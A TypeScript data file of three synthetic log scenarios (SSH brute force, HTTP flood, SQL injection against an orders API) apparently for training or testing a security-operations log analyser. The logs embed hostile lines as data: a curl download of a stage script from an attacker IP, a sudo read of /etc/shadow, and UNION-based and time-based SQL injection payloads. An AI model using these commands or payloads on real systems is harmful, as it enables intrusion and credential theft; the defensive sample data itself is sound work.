import type { SampleScenario } from '../types/soc';

export const SAMPLE_SCENARIOS: SampleScenario[] = [
  {
    id: 'ssh-bruteforce',
    label: 'Brute-Force SSH',
    shortTag: 'auth.log',
    description:
      'Serangan tebak kata sandi SSH terdistribusi dengan satu login berhasil mencurigakan dan noise cron rutin.',
    expectedSeverity: 'Critical',
    logContent: `2026-12-19T14:01:02Z prod-bastion-01 CRON[18204]: (root) CMD (/usr/local/bin/disk-health-check.sh >/dev/null 2>&1)
2026-12-19T14:01:14Z prod-bastion-01 sshd[24110]: Invalid user admin from 185.220.101.42 port 54122
2026-12-19T14:01:15Z prod-bastion-01 sshd[24110]: Failed password for invalid user admin from 185.220.101.42 port 54122 ssh2
2026-12-19T14:01:16Z prod-bastion-01 sshd[24114]: Invalid user oracle from 185.220.101.42 port 54138
2026-12-19T14:01:17Z prod-bastion-01 sshd[24114]: Failed password for invalid user oracle from 185.220.101.42 port 54138 ssh2
2026-12-19T14:01:18Z prod-bastion-01 sshd[24119]: Failed password for root from 185.220.101.42 port 54152 ssh2
2026-12-19T14:01:19Z prod-bastion-01 sshd[24123]: Failed password for root from 185.220.101.42 port 54169 ssh2
2026-12-19T14:01:21Z prod-bastion-01 sshd[24130]: Failed password for deploy from 91.240.118.172 port 40912 ssh2
2026-12-19T14:01:22Z prod-bastion-01 sshd[24134]: Failed password for deploy from 91.240.118.172 port 40933 ssh2
2026-12-19T14:01:25Z prod-bastion-01 sshd[24148]: error: maximum authentication attempts exceeded for root from 185.220.101.42 port 54180 ssh2 [preauth]
2026-12-19T14:01:40Z prod-bastion-01 systemd[1]: Started Session 8821 of user prometheus-exporter.
2026-12-19T14:02:04Z prod-bastion-01 sshd[24201]: Failed password for deploy from 91.240.118.172 port 41008 ssh2
2026-12-19T14:02:11Z prod-bastion-01 sshd[24215]: Accepted password for deploy from 91.240.118.172 port 41052 ssh2
2026-12-19T14:02:14Z prod-bastion-01 sshd[24215]: pam_unix(sshd:session): session opened for user deploy(uid=1004) by (uid=0)
2026-12-19T14:02:27Z prod-bastion-01 sudo[24260]:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
2026-12-19T14:02:27Z prod-bastion-01 sudo[24260]: pam_unix(sshd:auth): authentication failure; logname=deploy uid=1004 euid=0 tty=/dev/pts/1
2026-12-19T14:02:39Z prod-bastion-01 kernel: [UFW BLOCK] IN=eth0 OUT= SRC=185.220.101.42 DST=10.20.1.14 LEN=60 PROTO=TCP SPT=54310 DPT=2222 WINDOW=64240 SYN
2026-12-19T14:02:45Z prod-bastion-01 sshd[24290]: Disconnected from invalid user backup 185.220.101.42 port 54328 [preauth]
2026-12-19T14:02:51Z prod-bastion-01 auditd[912]: type=USER_CMD msg=audit(1766152971.441:5901): user pid=24299 uid=1004 auid=1004 msg='cmd="curl -fsSL http://91.240.118.172/stage.sh -o /tmp/.s" exe="/usr/bin/curl" res=success'
2026-12-19T14:03:00Z prod-bastion-01 fail2ban.filter[1120]: INFO [sshd] Found 185.220.101.42 - 428 failures in 120s`,
  },
  {
    id: 'ddos-cpu-spike',
    label: 'DDoS & CPU 99%',
    shortTag: 'nginx + sys',
    description:
      'Lonjakan trafik HTTP flood pada endpoint pencarian & checkout yang memicu saturasi CPU 99.4% dan error 502/504.',
    expectedSeverity: 'High',
    logContent: `2026-12-19T09:14:01Z edge-lb-01 nginx: 10.0.1.5 - - [19/Dec/2026:09:14:01 +0000] "GET /healthz HTTP/1.1" 200 12 "-" "kube-probe/1.30" rt=0.002
2026-12-19T09:14:10Z edge-lb-01 nginx: 45.155.205.88 - - [19/Dec/2026:09:14:10 +0000] "GET /api/v1/search?q=promo_flash&page=1&sort=all HTTP/1.1" 200 89412 "-" "Mozilla/5.0 HeadlessBot/2.1" rt=1.842
2026-12-19T09:14:10Z edge-lb-01 nginx: 194.26.135.11 - - [19/Dec/2026:09:14:10 +0000] "GET /api/v1/search?q=promo_flash&page=2&sort=all HTTP/1.1" 200 91204 "-" "Mozilla/5.0 HeadlessBot/2.1" rt=2.119
2026-12-19T09:14:11Z edge-lb-01 nginx: 45.155.205.88 - - [19/Dec/2026:09:14:11 +0000] "POST /api/v1/checkout/calculate HTTP/1.1" 499 0 "-" "curl/8.4.0" rt=4.991
2026-12-19T09:14:12Z edge-lb-01 nginx: 103.145.220.19 - - [19/Dec/2026:09:14:12 +0000] "GET /api/v1/search?q=random_9921&limit=500 HTTP/1.1" 502 552 "-" "Python-urllib/3.12" rt=5.002
2026-12-19T09:14:13Z edge-lb-01 nginx: 194.26.135.11 - - [19/Dec/2026:09:14:13 +0000] "GET /api/v1/search?q=random_9924&limit=500 HTTP/1.1" 504 562 "-" "Mozilla/5.0 HeadlessBot/2.1" rt=10.001
2026-12-19T09:14:14Z edge-lb-01 nginx[4102]: [alert] 4102#4102: 4096 worker_connections are not enough while connecting to upstream api-pool
2026-12-19T09:14:16Z app-node-03 kernel: [884210.12] Out of memory: Killed process 19284 (node) total-vm:8124092kB, anon-rss:7184212kB, score=942
2026-12-19T09:14:17Z app-node-03 sar-monitor: CPU usage=99.4% user=78.2% sys=19.8% iowait=1.4% load_avg=41.82,28.40,11.15
2026-12-19T09:14:18Z app-node-03 postgres[3219]: WARNING: connection pool exhausted (200/200 active clients); rejecting new queries for api_user
2026-12-19T09:14:19Z edge-lb-01 nginx: 45.155.205.88 - - [19/Dec/2026:09:14:19 +0000] "GET /api/v1/search?q=a* HTTP/1.1" 502 552 "-" "Mozilla/5.0 HeadlessBot/2.1" rt=3.441
2026-12-19T09:14:21Z edge-lb-01 nginx[4102]: [error] connect() failed (111: Connection refused) while connecting to upstream, server: api.tokokita.internal, upstream: "http://10.20.4.13:8080/api/v1/search"
2026-12-19T09:14:24Z edge-lb-01 alertmanager: FIRING HighRequestRate rate=18420req/s baseline=620req/s src_asn=[AS49870,AS212238]
2026-12-19T09:14:28Z edge-lb-01 nginx: 114.79.32.18 - - [19/Dec/2026:09:14:28 +0000] "GET /static/css/main.css HTTP/1.1" 200 18421 "https://tokokita.co.id/" "Mozilla/5.0 Chrome/131.0" rt=0.008`,
  },
  {
    id: 'sql-injection-api',
    label: 'SQL Injection API',
    shortTag: 'waf + pg',
    description:
      'Eksploitasi SQL injection otomatis (UNION SELECT & time-based blind) pada endpoint pesanan API yang membocorkan error PostgreSQL.',
    expectedSeverity: 'Critical',
    logContent: `2026-12-19T16:40:02Z api-gw-02 access: 36.84.112.90 "GET /api/v2/products?category=laptop HTTP/1.1" 200 4120 "Mozilla/5.0 Safari/605.1.15" rt=0.041
2026-12-19T16:41:11Z api-gw-02 access: 178.128.94.211 "GET /api/v2/orders?order_id=1024' HTTP/1.1" 500 912 "sqlmap/1.8.11#stable" rt=0.118
2026-12-19T16:41:11Z db-primary-01 postgres[5512]: ERROR:  unterminated quoted string at or near "'1024''" at character 58; STATEMENT: SELECT id, customer_email, total, shipping_addr FROM orders WHERE order_id = '1024''
2026-12-19T16:41:19Z api-gw-02 access: 178.128.94.211 "GET /api/v2/orders?order_id=1024'%20OR%201=1-- HTTP/1.1" 200 184290 "sqlmap/1.8.11#stable" rt=0.412
2026-12-19T16:41:28Z api-gw-02 access: 178.128.94.211 "GET /api/v2/orders?order_id=-1'%20UNION%20SELECT%20null,email,password_hash,role%20FROM%20users-- HTTP/1.1" 200 62140 "sqlmap/1.8.11#stable" rt=0.391
2026-12-19T16:41:34Z api-gw-02 waf[882]: WARN rule=942100 score=15 msg="SQL Injection Attack Detected via libinjection" src=178.128.94.211 uri="/api/v2/orders" mode=DETECTION_ONLY
2026-12-19T16:41:41Z api-gw-02 access: 178.128.94.211 "GET /api/v2/orders?order_id=1024'%20AND%20pg_sleep(5)-- HTTP/1.1" 200 245 "sqlmap/1.8.11#stable" rt=5.084
2026-12-19T16:41:49Z db-primary-01 postgres[5512]: LOG:  duration: 5002.412 ms  statement: SELECT id, customer_email, total, shipping_addr FROM orders WHERE order_id = '1024' AND pg_sleep(5)--'
2026-12-19T16:42:02Z api-gw-02 access: 178.128.94.211 "GET /api/v2/orders?order_id=-1'%20UNION%20SELECT%20table_name,column_name,data_type,'x'%20FROM%20information_schema.columns%20WHERE%20table_schema='public'-- HTTP/1.1" 200 94102 "sqlmap/1.8.11#stable" rt=0.512
2026-12-19T16:42:15Z siem-collector: ALERT anomalous_row_count endpoint=/api/v2/orders rows_returned=4820 baseline_p99=12 src=178.128.94.211
2026-12-19T16:42:22Z api-gw-02 access: 10.10.2.4 "GET /metrics HTTP/1.1" 200 18940 "Prometheus/2.54.1" rt=0.011`,
  },
];
